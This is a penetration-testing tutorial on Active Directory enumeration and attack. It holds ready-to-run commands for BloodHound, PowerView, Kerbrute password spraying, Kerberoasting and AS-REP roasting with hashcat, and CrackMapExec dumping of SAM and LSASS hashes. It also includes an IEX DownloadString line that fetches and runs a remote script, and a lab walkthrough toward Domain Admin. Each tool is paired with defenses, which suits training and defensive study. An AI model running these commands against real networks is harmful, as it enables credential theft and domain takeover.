# Option A — Active Directory Enumeration (Scanning & Enumeration)

Active Directory (AD) is the backbone of Windows enterprise networks. Enumerating AD surfaces attack paths that lead directly to Domain Admin.

---

## OSI Layer Context

| Layer | Relevance |
|-------|-----------|
| **L7 Application** | LDAP, Kerberos, SMB, DNS, RPC — all AD protocols |
| **L6 Presentation** | Kerberos ticket encoding, LDAP SASL |
| **L5 Session** | Kerberos TGT/TGS sessions, NTLM challenge-response |
| **L4 Transport** | TCP/UDP: 88 (Kerberos), 389 (LDAP), 445 (SMB), 3268 (Global Catalog) |
| **L3 Network** | DC IP addresses, site topology |

---

## Logical Order

```
1. Discover Domain Controllers (DNS, nmap port 88/389)
2. Enumerate domain users, groups, computers
3. Find privileged accounts and service accounts
4. Map attack paths: shortest path to Domain Admin
5. Identify Kerberoastable accounts
6. Identify AS-REP roastable accounts (no preauth)
7. Find ACL misconfigurations (WriteDACL, GenericAll)
8. Document all findings
```

---

## Tools

### BloodHound + SharpHound — AD Attack Path Mapping

```bash
# Start Neo4j (BloodHound database)
sudo neo4j start
# Access Neo4j: http://localhost:7474 → change default password

# Start BloodHound GUI
bloodhound &

# --- Collect data with SharpHound (run on target Windows machine) ---
# Transfer SharpHound.exe to target
# Then run:
# SharpHound.exe -c All
# SharpHound.exe -c All --domain corp.local --domaincontroller 192.168.1.10
# → creates a ZIP file with JSON files

# --- Collect from Kali with bloodhound-python ---
sudo apt install bloodhound -y
pip3 install bloodhound

bloodhound-python -d corp.local -u user -p password \
  -ns 192.168.1.10 -c All

# This creates JSON files in current directory

# Import into BloodHound:
# BloodHound GUI → Upload Data → select ZIP or JSON files

# --- Key queries inside BloodHound ---
# "Find Shortest Paths to Domain Admins"
# "Find All Domain Admins"
# "Find Principals with DCSync Rights"
# "Find Computers with Unsupported Operating Systems"
# "List all Kerberoastable Accounts"
# "Find AS-REP Roastable Users"
# "Find Computers Where Domain Users are Local Admin"

# Custom Cypher query (Neo4j query language):
# MATCH (u:User)-[:MemberOf*1..]->(g:Group {name:"DOMAIN ADMINS@CORP.LOCAL"}) RETURN u
```

**OSI Layer:** L7 (LDAP, SMB), L4  
**Weakness exposed:** Excessive AD permissions, Kerberoastable SPNs, AS-REP roastable accounts, DCSync rights  
**Defense:** Tiered admin model; remove unnecessary ACLs; quarterly BloodHound audits

---

### PowerView / PowerSploit — AD Enumeration via PowerShell

```bash
# Transfer PowerView.ps1 to target Windows machine
# Then in PowerShell:

# Import module
Import-Module .\PowerView.ps1
# Or: IEX(New-Object Net.WebClient).DownloadString('http://192.168.56.1:8000/PowerView.ps1')

# Domain info
Get-Domain
Get-DomainController

# Users
Get-DomainUser | select name,samaccountname,description,memberof,admincount
Get-DomainUser -SPN                    # Kerberoastable users (have SPN set)
Get-DomainUser -PreauthNotRequired     # AS-REP roastable

# Groups
Get-DomainGroup | select name
Get-DomainGroupMember "Domain Admins"

# Computers
Get-DomainComputer | select name,operatingsystem
Get-DomainComputer -Unconstrained      # Unconstrained delegation computers

# ACL misconfigurations
Find-InterestingDomainAcl -ResolveGUIDs | \
  select IdentityReferenceName,ObjectDN,ActiveDirectoryRights

# Local admin access
Find-LocalAdminAccess                  # where current user is local admin

# GPO enumeration
Get-DomainGPO | select displayname,gpcfilesyspath
Get-DomainGPOLocalGroup               # GPOs that set local admin

# Shares
Find-DomainShare -Verbose
Find-InterestingDomainShareFile        # search shares for sensitive files
```

**OSI Layer:** L7 (LDAP, SMB via PowerShell)  
**Weakness exposed:** Over-privileged accounts, GenericAll/WriteDACL ACLs, shared local admin passwords  
**Defense:** Principle of least privilege; Protected Users group; regular ACL audit

---

### ldapdomaindump — LDAP Enumeration to HTML Reports

```bash
# Install
sudo apt install python3-ldapdomaindump -y
# Or: pip3 install ldapdomaindump

# Dump with credentials
ldapdomaindump -u 'corp.local\user' -p 'password' \
  192.168.1.10 -o /tmp/ldap_dump/

# Anonymous bind attempt
ldapdomaindump 192.168.1.10 -o /tmp/ldap_dump_anon/

# Output files:
# domain_users.html, domain_groups.html, domain_computers.html
# domain_policy.html, domain_trusts.html
# → open in browser for readable AD overview

ls /tmp/ldap_dump/
firefox /tmp/ldap_dump/domain_users.html
```

**OSI Layer:** L7 (LDAP TCP 389/636)  
**Weakness exposed:** Full AD object dump — users, groups, computers, policies  
**Defense:** Disable anonymous LDAP bind; monitor LDAP query volume

---

### Kerbrute — Kerberos User Enumeration + Password Spray

```bash
# Install
wget https://github.com/ropnop/kerbrute/releases/latest/download/kerbrute_linux_amd64 \
  -O /usr/local/bin/kerbrute
chmod +x /usr/local/bin/kerbrute

# User enumeration via Kerberos (doesn't trigger bad-password lockout)
kerbrute userenum -d corp.local --dc 192.168.1.10 \
  /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt

# Password spray (try one password against all users — avoids lockout)
kerbrute passwordspray -d corp.local --dc 192.168.1.10 \
  /tmp/valid_users.txt 'Winter2026!'

# Brute-force a single user
kerbrute bruteuser -d corp.local --dc 192.168.1.10 \
  /usr/share/wordlists/rockyou.txt administrator
```

**OSI Layer:** L7 (Kerberos UDP/TCP 88)  
**Weakness exposed:** Valid usernames without triggering lockout; weak/seasonal passwords  
**Defense:** Disable Kerberos pre-auth rate limiting evasion by monitoring AS-REQ volume; MFA; long complex passwords

---

### GetNPUsers / GetUserSPNs (Impacket) — Kerberoasting & AS-REP Roasting

```bash
# AS-REP Roasting — accounts with no preauth required
python3 /usr/share/doc/python3-impacket/examples/GetNPUsers.py \
  corp.local/ -no-pass \
  -usersfile /tmp/users.txt \
  -dc-ip 192.168.1.10 \
  -outputfile /tmp/asrep_hashes.txt

# Crack AS-REP hashes
hashcat -m 18200 /tmp/asrep_hashes.txt /usr/share/wordlists/rockyou.txt

# Kerberoasting — request TGS for service accounts
python3 /usr/share/doc/python3-impacket/examples/GetUserSPNs.py \
  corp.local/user:password \
  -dc-ip 192.168.1.10 \
  -request \
  -outputfile /tmp/tgs_hashes.txt

# Crack TGS hashes (Kerberos 5 TGS-REP etype 23)
hashcat -m 13100 /tmp/tgs_hashes.txt /usr/share/wordlists/rockyou.txt
```

**OSI Layer:** L7 (Kerberos), L4 (TCP/UDP 88)  
**Weakness exposed:** Service accounts with weak passwords crackable offline  
**Defense:** Managed Service Accounts (MSAs) with auto-rotating 240-char passwords; AES-only Kerberos

---

### CrackMapExec (CME) — Swiss Army Knife for AD

```bash
# Install
sudo apt install crackmapexec -y

# SMB — check credentials across subnet
crackmapexec smb 192.168.1.0/24 -u administrator -p password

# Check if admin (Pwn3d! = local admin)
crackmapexec smb 192.168.1.0/24 -u user -H NTLM_HASH

# Enumerate shares
crackmapexec smb 192.168.1.10 -u user -p password --shares

# Enumerate users
crackmapexec smb 192.168.1.10 -u user -p password --users

# Enumerate groups
crackmapexec smb 192.168.1.10 -u user -p password --groups

# Dump SAM hashes (requires local admin)
crackmapexec smb 192.168.1.10 -u administrator -p password --sam

# Dump LSASS (requires local admin + SeDebugPrivilege)
crackmapexec smb 192.168.1.10 -u administrator -p password --lsa

# Execute command
crackmapexec smb 192.168.1.10 -u administrator -p password -x "whoami"

# WinRM (PowerShell remoting)
crackmapexec winrm 192.168.1.10 -u user -p password -x "whoami"

# LDAP enumeration
crackmapexec ldap 192.168.1.10 -u user -p password --query "(objectClass=user)" "cn"

# Password spraying
crackmapexec smb 192.168.1.0/24 -u users.txt -p 'Spring2026!' --continue-on-success
```

**OSI Layer:** L7 (SMB, WinRM, LDAP)  
**Weakness exposed:** Shared passwords, local admin access, credential reuse  
**Defense:** LAPS; unique local admin passwords; monitor CME-like access patterns in SIEM

---

## Hands-On Lab Scenario

**Target:** Windows Server 2016 AD lab (or use TryHackMe/HackTheBox AD rooms)

```bash
# Step 1 — Identify Domain Controller
sudo nmap -p 88,389,445,3268 192.168.1.0/24
# Port 88 open = Kerberos = Domain Controller

# Step 2 — Enumerate users via Kerbrute
kerbrute userenum -d corp.local --dc 192.168.1.10 \
  /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt

# Step 3 — AS-REP roasting (unauthenticated)
python3 /usr/share/doc/python3-impacket/examples/GetNPUsers.py \
  corp.local/ -no-pass -usersfile /tmp/found_users.txt -dc-ip 192.168.1.10

# Step 4 — Crack hashes
hashcat -m 18200 /tmp/asrep_hashes.txt /usr/share/wordlists/rockyou.txt

# Step 5 — With cracked credentials: Kerberoast
python3 /usr/share/doc/python3-impacket/examples/GetUserSPNs.py \
  corp.local/cracked_user:cracked_pass -dc-ip 192.168.1.10 -request

# Step 6 — BloodHound collection
bloodhound-python -d corp.local -u cracked_user -p cracked_pass \
  -ns 192.168.1.10 -c All

# Step 7 — Find path to Domain Admin in BloodHound GUI
```

---

## Security Weaknesses Summary

| Weakness | Impact | Mitigation |
|----------|--------|-----------|
| AS-REP roastable accounts | Offline hash crack without auth | Enable Kerberos preauth on all accounts |
| Service accounts with weak passwords (Kerberoasting) | Crack TGS hash → service account compromise | Managed Service Accounts; AES-only; 25+ char passwords |
| Excessive ACLs (GenericAll/WriteDACL) | Account takeover, path to DA | Quarterly ACL audit with BloodHound |
| Shared local admin passwords | PtH to entire estate | LAPS |
| Unconstrained delegation computers | TGT theft → impersonate any user | Migrate to constrained/resource-based delegation |
| Anonymous LDAP bind | Full AD object enumeration | Disable anonymous bind |
| DCSync rights for non-DCs | Full credential dump | Remove DCSync from non-DC accounts |
